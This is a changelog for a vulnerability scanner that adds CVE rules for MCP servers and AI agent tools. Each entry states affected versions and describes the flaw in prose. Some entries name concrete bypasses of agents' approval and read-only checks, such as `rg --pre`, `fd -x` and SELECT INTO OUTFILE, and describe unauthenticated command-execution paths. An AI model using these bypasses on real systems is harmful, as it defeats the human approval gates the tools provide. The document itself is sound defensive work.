source: `app/src/layout/dock/agent/AgentChat.ts` is absent at v3.7.0-beta.1 and ships in
v3.7.0-rc.1, building its engine with no `sanitize`; v3.8.10 still does; 916824d3 (2026-11-11)
turns sanitising on and runs each rendered reply through DOMPurify, in v3.8.11-alpha.2 and not
alpha.1.

The panel is SiYuan's own agent code, the line the earlier SiYuan image pins follow, but it is
the agent and not the MCP server, so the rule carries no MCP id and has no `MCP-` in its name.
Docker Hub has v3.7.0-rc.1 and no earlier v3.7.0 image, v3.8.10 and v3.8.11, and `latest` was the
v3.8.12 digest. v3.8.11-alpha.1 was pushed before the fix and reads as 3.8.11, so it goes
unreported. The OS-command step needs the desktop app, whose installs state no version AAK
reads; a browser opening the image's web UI has no Node.js integration. The record's packageURL
is `pkg:npm/siyuan`, which on npm is the plugin API typings (siyuan-note/petal, newest 1.3.0):
the feed entry it makes after `aak update` is live, but no release of that package reaches
3.7.0, which is measured. `AAK-MCP-SIYUAN-CVE-2026-126393-001`'s limitation said v3.8.9 fires it
alone; it now names this rule too.

### CVE-2026-137953 (not filed): new pin 2026-11-29

**Pydantic Deep gets `AAK-PYDANTICDEEP-CVE-2026-137953-001`: PyPI `pydantic-deep` from 0.2.18
below 0.4.0, HIGH.** The DeepResearch FastAPI app the wheel installs under `apps/deepresearch`
listened on 0.0.0.0:8080 with no credential on its HTTP routes or `/ws/chat`, so anyone who
reached it read sessions, event logs and workspace files, drove the agent and deleted sessions.
The record and GHSA-26gv-pq4g-6m85 give 0.2.18 below 0.4.0. Read in the wheels: 0.2.17 does not
ship the app (its sdist keeps it in `deepresearch/`, outside the wheel), which is where the range
starts; 0.2.18 and 0.3.50 run `uvicorn.run(app, host="0.0.0.0", port=8080)` with no check; 0.4.0
(25947c1f) binds 127.0.0.1 by default and adds `OperatorAccess`, an HTTP Basic check that will
not start without `DEEPRESEARCH_PASSWORD`. `latest` was 0.4.2, so a version must be stated.

The app's README starts it from a checkout (`uv run deepresearch`) or its own Dockerfile, so the
pin also reports projects that use pydantic-deep only as a library, and the rule says so. Not on
npm, not an MCP surface. The packageURL maps the record to PyPI, so `AAK-KNOWN-VULN-001` also
reports it after `aak update`, and stands down where this rule reports the same line.

### CVE-2026-137681 (not filed): new pin and launch row 2026-11-29

**DB-GPT gets `AAK-DBGPT-CVE-2026-137681-001`: PyPI `dbgpt-app` below 0.8.3, MEDIUM, and a
reviewed launch row for its images.** The agentic data API's react agent loaded whatever
datasource a chat request named in `ext_info.database_name`, with no ownership check, and handed
the agent its schema and `sql_query`, so one user read another's private datasource. VulDB's
record names DB-GPT by CPE only and lists 0.8.0, 0.8.1 and 0.8.2 affected and 0.8.3 unaffected;
the patch it names, 61a0460e, is in v0.8.3.

Read in the wheels and at the tags: `agentic_data_api.py` is absent at v0.7.5; `dbgpt-app`
0.8.0rc1, the first release on PyPI, 0.8.0 and 0.8.2 call `get_connector(database_name)`
unchecked; v0.8.3 asks `_require_database_access` first. PyPI's newest `dbgpt-app` was 0.8.2 on
2026-11-29, so every release there is affected and an unversioned reference is reported. The
`dbgpt` core wheel holds no `dbgpt_app` and is not read. Issue #3335, which the record cites, adds
that the service's own `dbgpt` datasource has no owner and still passes the v0.8.3 check; the
record does not claim that path and neither does the rule.

The flaw is DB-GPT's own agent code, so the registry artifact is pinned. The Docker Hub images
`eosphorosai/dbgpt-openai` (the compose file's and the docker guide's) and `eosphorosai/dbgpt`
(local models) are tagged by release: v0.8.0 to v0.8.2 affected, v0.8.3 fixed, and `latest` the
v0.8.3 digest of each. `data/cna_package_map.json` gets a launch row for eosphoros-ai/DB-GPT
naming both, read by `AAK-KNOWN-VULN-002` after `aak update`: a tag the record lists is reported
at MEDIUM, `latest`, no tag and the two-part `v0.8` as a launch whose release it cannot read, and
v0.8.3 or v0.7.5 not at all. No image pin: the launch row covers the images, as it does WhoDB's.

### CVE-2026-138077 (not filed): launch row 2026-11-29

**AgentDock gets a reviewed launch row and no rule: the images `ghcr.io/uvwt/agentdock` and
`agentdockio/agentdock`, tags 1.1.0 and 1.1.1, HIGH through `AAK-KNOWN-VULN-002`.** AgentDock is
a Go MCP runtime. With no `AGENTDOCK_AUTH_TOKEN` and OAuth off, the default, its Runtime
Management API (`internal/httpx/runtime_api.go`) took a loopback request with no credential and
no Host, Origin or Content-Type check, and `POST /internal/runtime/mcp` registers and starts a
stdio MCP server with any command, so a Quick Tunnel, a cross-site request or DNS rebinding
reached command execution (issue #257). VulDB's record names it by CPE and lists 1.1.0 and
1.1.1, with no fixed release.

The patch it names, 69cc02fa (#265), adds Host and Origin checks and a JSON Content-Type rule; it
is in v1.2.0 (2026-11-29) and not v1.1.1. Earlier releases lack even the loopback check: v1.0.1
applies it to the analytics route alone. The row matches the record's two releases only, as the
record lists them, and says so: v1.0.1 and earlier are not reported, nor is v1.2.0, and the feed
entry names no fixed release.

AgentDock ships release archives, installers, an install script and the two images, each tagged
`vX.Y.Z` with `dev-` and `browser-` variants, which the row reports as unreadable. The README's
MCP config names it by URL, which starts nothing, so the row lists no command, and nothing in
the README or docs starts its module with `go run`. npm's `agentdock` and PyPI's are other
projects. No rule and no image pin: the record names no fix to put a floor on.

### CVE-2026-138034 (not filed): no launch row 2026-11-29

**bigcommerce-api-mcp: out of scope again, no launch row.** The order asked for one. A launch
row matches argv[0] of an MCP config by file name, a module `go run` starts, an image in `docker`,
`podman` or `nerdctl run` arguments, compose files, manifests, Helm values or Dockerfiles, and,
for a row with a `repo`, an MCP config argument that is a `github.com/<owner>/<repo>` URL, with
the release after `@`, `#`, `/releases/tag/`, `/releases/download/`, `/tree/` or `/archive/`.
The server starts as `node <clone>/mcpServer.js`, so argv[0] is `node`; it is not Go; its only
image is a local build the user names (`docker build -t bigcommerce-mcp .`), and Docker Hub and
GHCR hold none. The one launcher that takes a repository URL is `npx git+https://github.com/...`,
and npx refuses a package with no `bin` ("could not determine executable to run", checked with
npm 10.9.8 on a local package); the package.json has none at v1.0.1 or on main, and
`npx github:owner/repo` is not a URL the reader matches anyway. The repository's one tag is
v1.0.1, the fix. So a row could match only a launch that does not start the server, and could
name no affected release if it did. Rechecked on 2026-11-29: npm and PyPI have no
`bigcommerce-api-mcp`, there is no GitHub release, and main is unchanged since 2026-10-02. A
published package, image or `bin`, or a tag of an affected release, would reopen it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-136638 | 5.9 | `pydantic-ai-harness` (PyPI) | **New pin** `AAK-PYDANTICAI-HARNESS-CVE-2026-136638-001` (MEDIUM): 0.24.0 up to 0.73.0, read in the wheels; a stated version required. Its own rule beside CVE-2026-133161's, whose floor stays. Not an MCP surface. | #1293 |
| CVE-2026-137469 | 7.5 | SiYuan (container image `b3log/siyuan`) | **New image pin** `AAK-SIYUAN-CVE-2026-137469-001` (HIGH): v3.7.0 up to v3.8.10, read at the tags. The desktop app states no version AAK reads. | not filed |
| CVE-2026-137953 | 8.6 | `pydantic-deep` (PyPI) | **New pin** `AAK-PYDANTICDEEP-CVE-2026-137953-001` (HIGH): 0.2.18 up to 0.3.50, read in the wheels; a stated version required. Not an MCP surface. | not filed |
| CVE-2026-137681 | 5.3 | DB-GPT (`dbgpt-app` on PyPI; images `eosphorosai/dbgpt-openai`, `eosphorosai/dbgpt`) | **New pin** `AAK-DBGPT-CVE-2026-137681-001` (MEDIUM): every `dbgpt-app` on PyPI, 0.8.0rc1 to 0.8.2, read in the wheels; PyPI has no 0.8.3. A reviewed launch row for the images, for `AAK-KNOWN-VULN-002`. | not filed |
| CVE-2026-138077 | 7.3 | AgentDock (images `ghcr.io/uvwt/agentdock`, `agentdockio/agentdock`) | **Launch row** for `AAK-KNOWN-VULN-002`: the record's 1.1.0 and 1.1.1 only, no fixed release named (v1.2.0 carries the fix). No rule. | not filed |

## 2026-11-28 (v0.6.37): Crypto APIs, Bagel, WhoDB and mcp-video-analyzer, 4 new rules

Five VulnCheck records published on 27 Nov, read against NVD's API record and the CVE record as
saved on 2026-11-28 (tests/fixtures/nvd_cna), and against the npm tarballs, the bagel-mcp wheels
and WhoDB's release tags. The watcher has filed none of them. Four are version pins; WhoDB's
binary and image are also a launch row for `AAK-KNOWN-VULN-002`; bigcommerce-api-mcp ships
nothing AAK can read. Each claim is measured on a firing fixture and a negative one, in
tests/test_cve_batch_2026_11_28.py.

### CVE-2026-138026 (not filed): new pin 2026-11-28

**Crypto APIs gets `AAK-MCP-CRYPTOAPIS-CVE-2026-138026-001`: fourteen npm packages
`@cryptoapis-io/mcp-*`, each below its own fix, HIGH.** Run with `--transport http` and
`--api-key`, each server listened on 0.0.0.0 by default and served `/mcp` with no credential check,
so anyone who reached the port called its tools with the operator's key. The record names
fourteen packages, one more than the order counted, and the vendor's GHSA-mhj6-wq83-cqf5 names the
same fourteen with the same fixes: `mcp-aml` 0.2.0; `mcp-blockchain-events`, `mcp-blockchain-fees`,
`mcp-broadcast` and `mcp-prepare-transactions` 0.5.0; the other nine 0.4.0. One rule, a row per
package, so each is judged at its own fix and a file that lists two affected packages reports both.

Read in the tarballs: `mcp-address-history` 0.1.0 and 0.3.1 and `mcp-blockchain-events` 0.4.0 mount
an express route on `/mcp` with no check and default `--host` to 0.0.0.0; `mcp-address-history`
0.4.0 and `mcp-blockchain-events` 0.5.0 hand HTTP to `@cryptoapis-io/mcp-shared` 0.4.0, which binds
127.0.0.1 and refuses a wider bind that has a startup key and no `--auth-token`. npm's registry
agrees for all fourteen: each fix is the package's 2026-09-24 release and requires mcp-shared 0.4.0,
every release before it requires an mcp-shared below 0.4.0, and each package's first release is
0.1.0. Every `latest` (0.4.0, 0.5.0 or 0.6.0) is fixed, so a version must be stated. The names are
scoped, so there is no PyPI twin. The CNA record's packageURLs map all fourteen to npm, so
`AAK-KNOWN-VULN-001` also reports them after `aak update`, and stands down where this rule reports
the same line.

### CVE-2026-138027 (not filed): new pin 2026-11-28

**Bagel gets `AAK-MCP-BAGEL-CVE-2026-138027-001`: PyPI `bagel-mcp` below 2.5.5, HIGH.** The
`query_messages` tool, annotated read-only, ran the caller's SQL on an ordinary DuckDB connection,
so `read_csv_auto`, `COPY ... TO` and httpfs read and wrote files and made requests. Read in the
wheels: 2.5.1, the first release on PyPI, and 2.5.4 pass the statement to `relation.query` on the
thread's default connection; 2.5.5 accepts one SELECT and runs it on a connection with external
access and extension autoloading off and its configuration locked. The vendor's
GHSA-gx2g-3pch-43q5 gives the same range and also fixes an rsync command injection that has no CVE
id. `latest` was 2.5.6, fixed, so a version must be stated, and the rule reads the README's
`uvx --from "bagel-mcp[ros]==<v>" bagel-mcp` form. npm has no `bagel-mcp`; PyPI's `bagel` is
Neurobagel's. The CNA record's packageURL maps it to PyPI, so `AAK-KNOWN-VULN-001` also reports it
after `aak update`, and stands down where this rule reports the same line.

Extelligence also publishes images on GHCR (`ghcr.io/extelligence-ai/bagel/px4`, `.../ros2-humble`)
tagged by release from 2.0.0 to 2.5.6, the flaw being in Bagel's own MCP tool. They are not read
here: an image pin needs the tags at both ends read first, and this batch read only the wheels.

### CVE-2026-138032 (not filed): new pin 2026-11-28

**WhoDB gets `AAK-MCP-WHODB-CVE-2026-138032-001`: npm `@clidey/whodb-cli`, `@clidey/whodb` and
`whodb` from 0.88.0 below 0.132.0, MEDIUM.** The MCP server's `whodb_query` tool decided what a
write is from keywords, and INTO, OUTFILE and DUMPFILE were not among them, so a statement that
begins with SELECT and writes ran without the approval `--confirm-writes` asks for, and past
read-only mode where the database did not refuse it.

The flaw is in WhoDB's own MCP code, so it is pinned. The two gates are `cli/pkg/mcp/validation.go`
(read-only) and `cli/pkg/mcp/tools.go` (`--confirm-writes`, `!sqlguard.IsReadOnly`). From 0.88.0 the
first did its own first-keyword test; from 0.123.0, by the vendor's account, both ask
`core/src/sqlguard`, which sits under `core/` but at 0.131.0 is called by the CLI alone: the MCP
tools, `cli/pkg/mcp/read_tools.go` and the CLI's own read-only mode
(`cli/internal/database/manager.go`). The web app's GraphQL resolvers
(`core/graph/schema.resolvers.go`), its AI stream handler and `core/src/bamlconfig/chat_baml.go` do
not call it at 0.131.0, and the only MCP source tree in the repository at that tag is `cli/pkg/mcp`.

The record's packageURL is `pkg:github/clidey/whodb`, which no package row can override, but the CLI
ships on npm as `@clidey/whodb-cli` (0.1.0 and 0.87.0, then 0.88.0, the record's lower bound, to
0.139.0), each release requiring its platform binaries at its own number. `@clidey/whodb` and
`whodb` are wrappers: every one of their thirteen releases (0.1.0, then 0.127.0 to 0.139.0) requires
exactly `@clidey/whodb-cli` at its own number, not a range, so a wrapper's version is the CLI's and
each is judged on its own; their affected releases are 0.127.0 to 0.131.0. 0.1.0 of all three ships
no binary at all (the linux-x64 package is 328 bytes). All three name clidey/whodb as their
repository. One row reads the three names, so a lockfile with a wrapper and the CLI reports once.

Read at the tags and in the npm linux-x64 binaries: 0.87.0 has the `whodb_query` tool and no
statement check (no `validation.go`, no `mcp.ValidateSQLStatement` symbol), 0.88.0 adds
`ValidateSQLStatement` judging the first keyword, 0.131.0 asks sqlguard's list of mutating keywords,
and 0.132.0 (commit 9de47fb) calls any statement its read grammar cannot parse a write
(`sqlguard.understoodRead` is in the 0.132.0 binary and not in 0.131.0). The vendor's
GHSA-pvf2-6h4x-r24j and GHSA-6mr5-wx6p-65fg name 0.134.0 as patched with ranges that end at 0.131.0;
the rule follows the record and the code, 0.132.0. `latest` was 0.139.0, so a version must be
stated.

Each mechanism reads its own launch forms. The pin reads manifests and `npx` launches: a
package.json dependency or script, an `npx -y @clidey/whodb-cli@<v>` launch in an MCP config, and
lockfile entries. The binary from Homebrew, the install script or `npm install -g`, and the Docker
Hub image `clidey/whodb-cli`, state no version the pin reads, so `data/cna_package_map.json` gets a
reviewed launch row for clidey/whodb, read by `AAK-KNOWN-VULN-002` only after `aak update`: argv[0]
`whodb` or `whodb-cli` in an MCP config, by name or path, reported as a launch whose release it
cannot read (MEDIUM), and the image in `docker`, `podman` or `nerdctl run` arguments, compose files,
Kubernetes manifests, Helm values and Dockerfiles, reported at MEDIUM for a tag from 0.88.0 below
0.132.0 and as unreadable for `latest` or no tag. Docker Hub has tags 0.90.0 to 0.139.0, and 0.132.0
only as `0.132.0-amd64` and `0.132.0-arm64`, which semver reads as pre-releases of 0.132.0, so those
two are reported though fixed. The `clidey/whodb` web image holds no MCP server and is not in the
row. No image pin: the launch row covers the image, and the bundled feed does not carry the record
until `aak update`.

### CVE-2026-138033 (not filed): new pin 2026-11-28

**mcp-video-analyzer gets `AAK-MCP-VIDEOANALYZER-CVE-2026-138033-001`: npm `mcp-video-analyzer`
below 0.10.1, MEDIUM.** A URL whose path ends in a video extension went to the direct adapter,
which fetched it with no host, scheme or address check and followed redirects. Read in the
tarballs: 0.2.0, the first release and the record's lower bound, and 0.10.0 call `fetch(url)` as
given; 0.10.1 checks every hop with `assertPublicUrl`, follows redirects by hand and blocks
metadata addresses even when `MCP_ALLOW_PRIVATE_URLS` is set. The vendor's GHSA-hpmc-4g74-v53v
gives the same fix. `latest` was 0.12.0, fixed, so a version must be stated. PyPI has no
`mcp-video-analyzer`. The CNA record's packageURL maps it to npm, so `AAK-KNOWN-VULN-001` also
reports it after `aak update`, and stands down where this rule reports the same line.

### CVE-2026-138034 (not filed): out of scope 2026-11-28

**bigcommerce-api-mcp: out of scope, no rule and no launch row.** Before 1.0.1 the `/sse` and
`/messages` routes skipped the `authenticateRequest` middleware, so anyone who reached the port
called the tools with the operator's BigCommerce API key; commit 6680235 wires it in. The record's
packageURL is `pkg:github/isaacgounton/bigcommerce-api-mcp`, and nothing a project writes names an
affected release: npm and PyPI have no `bigcommerce-api-mcp`, the package.json has no `bin`, the
README runs `node <clone>/mcpServer.js` from a git clone and builds a local image it tags
`bigcommerce-mcp`, the owner's Docker Hub namespace holds one other image and GHCR serves no public
image under either name, and the repository has one tag, `v1.0.1`, the fix and no GitHub release.
1.0.0 lived only in package.json, untagged. A launch row would match no command, image or tagged
repository reference. A published package or image, or a tag of an affected release, would reopen
it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-138026 | 7.3 | `@cryptoapis-io/mcp-*`, fourteen packages (npm) | **New pin** `AAK-MCP-CRYPTOAPIS-CVE-2026-138026-001` (HIGH): `mcp-aml` up to 0.1.0; `mcp-blockchain-events`, `-blockchain-fees`, `-broadcast`, `-prepare-transactions` up to 0.4.x; the other nine up to 0.3.x, read in the tarballs and npm's registry. | not filed |
| CVE-2026-138027 | 7.5 | `bagel-mcp` (PyPI) | **New pin** `AAK-MCP-BAGEL-CVE-2026-138027-001` (HIGH): up to 2.5.4, read in the wheels. | not filed |
| CVE-2026-138032 | 5.3 | WhoDB CLI (`@clidey/whodb-cli`, `@clidey/whodb`, `whodb` on npm; binary and image `clidey/whodb-cli`) | **New pin** `AAK-MCP-WHODB-CVE-2026-138032-001` (MEDIUM): 0.88.0 up to 0.131.0, read at the tags and in the npm binaries; a reviewed launch row for `AAK-KNOWN-VULN-002`. | not filed |
| CVE-2026-138033 | 6.1 | `mcp-video-analyzer` (npm) | **New pin** `AAK-MCP-VIDEOANALYZER-CVE-2026-138033-001` (MEDIUM): 0.2.0 up to 0.10.0, read in the tarballs. | not filed |
| CVE-2026-138034 | 7.5 | bigcommerce-api-mcp (GitHub only) | **Out of scope**: no package, image or tag of an affected release to read; a published artifact or an affected tag would reopen it. | not filed |

## 2026-11-26 (v0.6.37): GitLab EE's MCP OAuth SSRF and pain001-mcp, 2 new rules

Two records published on 25 Nov, read against NVD's API record and the CVE record as saved on
2026-11-26 (tests/fixtures/nvd_cna), and against GitLab's 19.6.2 patch release and the pain001-mcp
wheels. The watcher filed CVE-2026-136620 as #1286 and, at 21:31Z that day, CVE-2026-135221 as
#1290. Each claim is measured on a firing fixture and a negative one, in
tests/test_cve_batch_2026_11_26_intake.py and tests/test_container_image_pins.py.

### CVE-2026-135221 (#1290): new image pin 2026-11-26

**GitLab EE gets `AAK-MCP-GITLAB-CVE-2026-135221-001`: the Docker Hub image `gitlab/gitlab-ee`
from 18.10 below 19.4.11, 19.5 below 19.5.9 and 19.6 below 19.6.2, MEDIUM.** Insufficient URL
validation in the MCP server's OAuth handling let an authenticated user make the instance request
internal network resources. GitLab's 19.6.2 patch release lists it under the MCP server OAuth token
endpoint handler, so it is the app's own MCP code, the line CVE-2026-123142 was pinned on. Both the
release post and the CNA record name EE alone, so `gitlab/gitlab-ce` gets no row. The ranges are
the vendor's and were not read in the source. The same patch day shipped 19.3.10, 19.2.11,
19.1.11, 19.0.12 and 18.11.15, which GitLab's stated range still includes, so the rule reports
them. Docker Hub had `19.4.11-ee.0`, `19.5.9-ee.0` and `19.6.2-ee.0`, no `19.4.9-ee.0`, and
`latest` was the 19.6.2 digest, fixed. The record maps to no registry package, so the advisory feed
never carries it.

### CVE-2026-136620 (#1286): new pin 2026-11-26

**pain001-mcp gets `AAK-MCP-PAIN001-CVE-2026-136620-001`: PyPI `pain001-mcp` from 0.0.72 below
0.0.80, HIGH.** The `commit_payment_batch` tool wrote the committed XML to `output_file_path` as
given, so a caller that had staged a batch could create or overwrite any file the server can
write. Read in the wheels: 0.0.71 has no `commit_payment_batch`, 0.0.72 and 0.0.79 write the path
with its parents created, and 0.0.80 resolves it inside one output directory, writes only `.xml`
and never replaces a file. The vendor's GHSA-hqw7-q8v2-pq3m gives the same range. `latest` was
0.0.91, fixed, so a version must be stated, and npm has no `pain001-mcp`. The CNA record's
packageURL maps it to PyPI, so `AAK-KNOWN-VULN-001` also reports it after `aak update`, and stands
down where this rule reports the same line.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-135221 | 6.3 | GitLab EE (image `gitlab/gitlab-ee`) | **New image pin** `AAK-MCP-GITLAB-CVE-2026-135221-001` (MEDIUM): 18.10 up to 19.4.10, 19.5 up to 19.5.8, 19.6 up to 19.6.1, on the vendor's ranges. | #1290 |
| CVE-2026-136620 | 7.1 | `pain001-mcp` (PyPI) | **New pin** `AAK-MCP-PAIN001-CVE-2026-136620-001` (HIGH): 0.0.72 up to 0.0.79, read in the wheels. | #1286 |

## 2026-11-26 (v0.6.37): the 77 records the watcher held back, 37 new rules

With ten issues open from 15 to 25 Nov the watcher filed nothing new, and 77 records it would have
filed waited behind them; two of them, CVE-2026-119351 and CVE-2026-130796, left its seven-day
window unfiled. Each is read here against NVD's API record and its CVE record as saved on 2026-11-26
(tests/fixtures/nvd_cna), the vendor's advisory where there is one, OSV, and the published
artifacts or the source at the tags each paragraph names. The watcher filed five of them as issues
on 2026-11-26, #1277 to #1281, before this section landed; the rest have no issue. Each claim is
measured with the scanner on a firing fixture and a negative one, in
tests/test_cve_batch_2026_11_26_feeds.py, `_cores.py`, `_servers.py`, `_images.py` and `_apps.py`.
Two standing rulings decided several records: a CVE rule does not claim a package its record does
not name (2026-10-17, #1026), so the earlier `@doist/todoist-ai` name and PyPI's `arcadedb-embedded`
are stated limitations, not rows; and a self-hosted app is pinned by image tag when the flaw is in
its own MCP code (2026-11-11), so Mattermost's GitLab plugin and NocoDB's password reset are not.

### CVE-2026-130796 (not filed): new pin and image pin 2026-11-26

**Flowise gets `AAK-MCP-FLOWISE-CVE-2026-130796-001`: npm `flowise` and the Docker Hub image
`flowiseai/flowise` from 3.1.3, `latest` and unversioned references included, HIGH, with no fixed
release.** `GET /api/v1/public-chatflows/:id` needs no login and, for a chatflow marked public,
answers with the whole row, sanitizing `flowData` alone, so the bearer token of the chatflow's MCP
server goes with it. Read in the npm tarballs: the `mcpServerConfig` column, the `mcp-server`
service and the `/api/v1/mcp/:chatflowId` endpoint are absent at 3.0.13, 3.1.0, 3.1.1 and 3.1.2 and
present at 3.1.3 and 3.1.4, whose handler file is the same; the handler returns `...chatflow` at
3.1.2 too, where there is no token to return. So NVD's "3.1.3 through 3.1.4" is right at both ends,
and 3.1.4 is the last release of a project that ended on 2026-08-31. On 2026-11-20 this record was
only named in the remediation of `AAK-FLOWISE-CVE-2026-119978-001`, which reports every release from
1.4.6 for a sandbox flaw off the MCP surface. This flaw is in Flowise's own MCP server and starts at
3.1.3, so joining that rule would name it on 1.4.6 to 3.1.2; it gets a rule, and the two older
rules' remediation now points to it. The image tags are the releases and the Dockerfile at the
`flowise@3.1.4` tag runs `npm install -g flowise`; `latest` was built on 2026-07-29 at 16:24 UTC,
six hours after npm had 3.1.4, so it is reported. The older Flowise rules read no image, and
`flowiseai/flowise-worker` runs the queue worker alone. VulnCheck's record names `pkg:npm/flowise`,
so after `aak update` the advisory feed reads it as well, and stands down on the line the rule
reports.

### CVE-2026-130750 (not filed): new pin 2026-11-26

**Network-AI gets `AAK-MCP-NETWORKAI-CVE-2026-130750-001`: npm `network-ai` from 5.11.0 below
5.17.2, MEDIUM.** `McpStreamableServer` copies a localhost Origin into `Access-Control-Allow-Origin`
on any bind address, so a page with such an Origin reads `GET /tools` and `GET /health`, the two
routes with no token check; `/mcp` keeps its own. It is the defect 5.15.2 fixed in the SSE transport
(`AAK-MCP-NETWORKAI-CVE-2026-109332-001`, LOW), in the other transport and with another range and
severity, so a rule of its own and the LOW floor stays. Read in the npm tarballs:
`lib/mcp-transport-http` is absent at 5.10.0 and 5.10.2, arrives in 5.11.0, is the same file at
5.11.0, 5.15.2, 5.15.5, 5.17.0 and 5.17.1, and reflects only on a loopback bind at 5.17.2, 6.0.0 and
6.0.1. The package's commands do not start this server, which the limitations say. The watcher
titled the record against `AAK-NETWORKAI-CVE-2026-120311-001`, whose floor is for path traversal.
VulnCheck scores it 6.2 and the vendor's advisory low; the rule takes NVD's band. `latest` was
6.0.1, so a stated version is required.

### CVE-2026-83816 and CVE-2026-83817 (not filed): new pin 2026-11-26

**CodeWhale gets `AAK-CODEWHALE-CVE-2026-83816-001`: npm `codewhale` below 0.9.0, HIGH, one rule for
both.** GHSA-3mgh-93r5-r7jf: `exec_shell` took `fd -x`, `rg --pre` and `git grep
--open-files-in-pager` for read-only commands and ran them with no prompt. GHSA-8hp3-xxrg-v9c8: a
scheduled automation ran with every tool call approved when its creator left `auto_approve` out.
Both advisories open with the maintainers' own resolution, 0.8.67 and earlier affected and 0.9.0
fixed in 208421b9, which is also OSV's range. Read in the source at the tags: the read-only
classifier is absent at v0.8.59 and decides the approval from v0.8.60; the automation's
`auto_approve` is a constant `Some(true)` at v0.8.41, v0.8.57 to v0.8.64 and older tags, an option
defaulting to true at v0.8.65, v0.8.66 and v0.8.67; v0.9.0 refuses the flags that run a program and
defaults the option to false, and v0.10.4 does both still. So every release npm has under the name
(it begins at 0.8.41) is affected below 0.9.0, and the rule has no lower bound. The npm package
downloads the release binary of its own version. The 0.8.64 floor of
`AAK-MCP-CODEWHALE-CVE-2026-75858-001` belongs to two other flaws and stays; `deepseek-tui`, which
that rule also reports, is in neither advisory and is not added. The flaws are in the agent's own
shell and scheduler, so the rule has no MCP area and no MCP id, as AgentScope's Bash tool had none.
`latest` was 0.10.4, so a stated version is required. After `aak update` the feed reads OSV's
records too and stands down on the line the rule reports, and it reads the crate: a Cargo.lock that
resolves `codewhale-tui` 0.8.67 is reported by `AAK-KNOWN-VULN-001`, 0.9.0 is not.

### CVE-2026-119346 to CVE-2026-119351 (not filed): left to the advisory feed

**Next.js's six November records get no pin.** Cookies copied into a public response header on Edge
routes (CVE-2026-119346, GHSA-f3mh-rxg3-f5g2), the image optimizer's SVG check (CVE-2026-119347,
GHSA-7qx7-33qx-rqx2), response framing behind a reverse proxy (CVE-2026-119348,
GHSA-pc58-hwjq-p385), and three `use cache` or Cache Components keys (CVE-2026-119349,
GHSA-rhh4-g77r-r9qj; CVE-2026-119350, GHSA-vvgp-ww4w-46vf; CVE-2026-119351, GHSA-vc7v-qv4w-wrv8).
None is on the dev server's MCP endpoint, which is what `AAK-MCP-NEXTJS-CVE-2026-94486-001` reports,
so its 16.3.8 floor stays, as for CVE-2026-119790 and the `next` records of 2026-11-11. The GitHub
CNA records name `vercel/next.js` and no package, so OSV's records are what `aak update` reads.
Measured with them: `AAK-KNOWN-VULN-001` reports, at MEDIUM, `next` 15.0.0 and 15.5.28 for the first
three, 16.0.0 and 16.1.7 for those and CVE-2026-119349, 16.2.0 and 16.3.8 for CVE-2026-119351 as
well, 16.4.0 and 16.4.4 for all six, 9.5.5 and 14.2.35 for CVE-2026-119348, whose record starts at
the first release, and 15.5.29, 16.4.5 and 16.4.6 for none. The bundled feed holds none, so without
`aak update` none is reported. npm has 15.5.29 and 16.4.5, and by GitHub's compare each commit the
records cite is in the tag named as fixed and not in the one before it; the flaws were not read in
the code and the lower bounds are the vendor's.

### CVE-2026-134311 to CVE-2026-134315, CVE-2026-134318 and CVE-2026-134320 to CVE-2026-134322 (not filed): left to the advisory feed

**Better Auth's nine VulnCheck records get no pin, and the 1.6.13 floor of
`AAK-MCP-BETTERAUTH-CVE-2026-53512-001` stays.** That rule reports the OAuth provider an MCP server
runs: the `mcp` and `oidcProvider` plugins and `@better-auth/oauth-provider`. These are the admin
plugin's phone fields (CVE-2026-134311), social sign-in's email check (CVE-2026-134312), MySQL
serial ids in the two adapters (CVE-2026-134313), the email OTP plugin (CVE-2026-134314), email
change links (CVE-2026-134315), organization roles (CVE-2026-134318), passkeys (CVE-2026-134320),
session revocation (CVE-2026-134321) and the phone number plugin (CVE-2026-134322, the one HIGH at
8.1). All are fixed in 1.7.16 and 1.8.0-beta.5. No fix is in the MCP or OAuth provider code:
`better-auth` 1.7.15 ships neither the `mcp` nor the `oidcProvider` plugin, and
`@better-auth/oauth-provider` 1.7.15 and 1.7.16 differ only in their version numbers and chunk
names. Read in the npm tarballs: each fix is absent at 1.7.15 and 1.8.0-beta.4 and present at 1.7.16
and 1.8.0-beta.5, and 1.6.35, the newest 1.6 release (2026-11-19), has none of them, so the 1.6 line
is affected through its newest release. Lower bounds are the records', but for one that was read:
`/admin/update-user` is absent at 1.2.12 and present at 1.3.0, where VulnCheck's range starts (the
vendor's advisory gives none). The passkey plugin is in `better-auth` 1.3.34 and gone from 1.4.0,
which is where CVE-2026-134320's `better-auth` range ends. The records name their packages by
packageURL, so `aak update` maps all nine. Measured with them: `AAK-KNOWN-VULN-001` reports 1.6.35,
1.7.15, 1.8.0-beta.0 and 1.8.0-beta.4 and stays quiet at 1.7.16, 1.7.28, 1.8.0-beta.5 and
1.8.0-beta.11, on `better-auth` for eight of the nine, on `@better-auth/kysely-adapter` and
`@better-auth/drizzle-adapter`, and on `@better-auth/passkey`; `better-auth` 1.2.0-beta.18 and
1.3.34 are reported for CVE-2026-134320 and 1.4.0 is not. Each range's low end fires, and the npm
release below it, where there is one, does not. CVE-2026-134320 scores 3.1 and reports at MEDIUM,
the feed's lowest level, and CVE-2026-134322 at HIGH. OSV holds these CVEs with git ranges alone,
and none is bundled, so without `aak update` none of the nine is reported.

### CVE-2026-135287 (not filed): left to the advisory feed

**LiteLLM's callback injection gets no pin.** A caller's `callbacks`, `service_callback`,
`logger_fn` or `litellm_disabled_callbacks` field reached process-wide logging, so one request
turned an observability integration on for every user of the worker (GHSA-34v7-jqrg-944p, MEDIUM,
5.4). It is the proxy's request handling, no MCP path, as the two LiteLLM records of 2026-11-11
were, so no rule names it and no floor moves. Read in the wheels: 1.62.1 does not read `callbacks`
from the request and 1.62.4 does; 1.83.14 passes the four fields through and 1.84.0 strips them
(`_UNTRUSTED_ROOT_CONTROL_FIELDS`), so the record's range holds at both ends. The vendor's advisory
gives the range below 1.84.0 and names 1.84.4 as patched. Every affected release is below the 1.84.0
floor of `AAK-MCP-LITELLM-CVE-2026-59822-001`, a HIGH rule for MCP flaws, so a scan without
`aak update` still reports the release, under those. Measured with NVD's record, which names
